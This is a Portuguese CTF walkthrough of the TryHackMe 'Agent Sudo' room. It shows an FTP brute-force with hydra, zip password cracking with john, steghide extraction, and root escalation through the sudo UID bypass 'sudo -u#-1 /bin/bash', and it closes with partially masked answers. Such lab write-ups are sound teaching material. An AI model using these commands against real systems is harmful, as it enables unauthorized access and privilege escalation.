# Agent Sudo

[Sala na TryHackMe](https://tryhackme.com/room/agentsudoctf) · Challenge · HTTP, FTP, esteganografia e sudo

## Reconhecimento e agente

Inicie apenas a Lab Machine e conecte a Kali local à VPN da mesma região. Varra o IP da sala com `nmap -Pn -sC -sV <IP>` e anote as portas abertas. A página HTTP sugere que a resposta varia conforme o cabeçalho `User-Agent`. Use `curl -A '<LETRA>' http://<IP>/` com as letras do alfabeto para localizar a página secreta e identificar o primeiro agente.

## FTP e arquivos ocultos

Com o nome encontrado, teste uma wordlist apenas para essa conta FTP no alvo da sala:

```bash
hydra -l <AGENTE> -P /usr/share/wordlists/rockyou.txt <IP> ftp
```

Entre no FTP e baixe o bilhete e as imagens. O bilhete indica que uma senha foi escondida em uma foto. Examine os arquivos com `file` e `binwalk`: um PNG contém um ZIP anexado. Extraia o arquivo, obtenha seu hash e teste a senha com John:

```bash
binwalk -e cutie.png
zip2john <ZIP_EXTRAIDO> > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
john --show zip.hash
```

O texto dentro do ZIP inclui uma sequência Base64. Decodifique-a para obter a frase usada no JPEG:

```bash
printf '%s' '<TEXTO_BASE64>' | base64 -d
steghide extract -sf cute-alien.jpg
```

Leia o arquivo extraído pelo `steghide`. Ele identifica o segundo agente e sua senha SSH. Entre por `ssh <AGENTE>@<IP>` e leia a flag do usuário. Há também uma foto no diretório do usuário: faça uma busca reversa da imagem para nomear o incidente histórico pedido pela sala.

## Elevação de privilégios

Na sessão SSH, execute `sudo -l` e `sudo --version`. A regra permite `/bin/bash` como usuários diferentes de root. Pesquise a CVE da versão instalada que permite contornar a exclusão do UID de root; anote seu identificador para a pergunta. Confirme os pré-requisitos antes de testar o desvio:

```bash
sudo -u#-1 /bin/bash
whoami
```

Leia `/root/root.txt` e o nome de Agent R na mensagem final. Envie as respostas individualmente, confirme 100% na sala e encerre a Lab Machine.

## Referência complementar

- [Análise técnica de Agent Sudo](https://medium.com/@sagedahmed077/agent-sudo-thm-walkthrough-b65ea624a3bb) — detalha a cadeia entre User-Agent, FTP, binwalk, steghide e sudo.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | Iniciar máquina | Sem resposta; clique em **Check** |
| - | 2 | Número de portas abertas | `...` |
| - | 3 | Como acessar a página secreta | `use...` |
| - | 4 | Nome do agente | `chr...` |
| - | 5 | Senha FTP | `cry...` |
| - | 6 | Senha do ZIP | `ali...` |
| - | 7 | Senha de esteganografia | `Are...` |
| - | 8 | Outro agente | `jam...` |
| - | 9 | Senha SSH | `hac...` |
| - | 10 | Flag do usuário | `b03...` |
| - | 11 | Incidente da foto | `Ros...` |
| - | 12 | CVE de elevação | `CVE...` |
| - | 13 | Flag root | `b53...` |
| - | 14 | Nome do agente R | `Des...` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
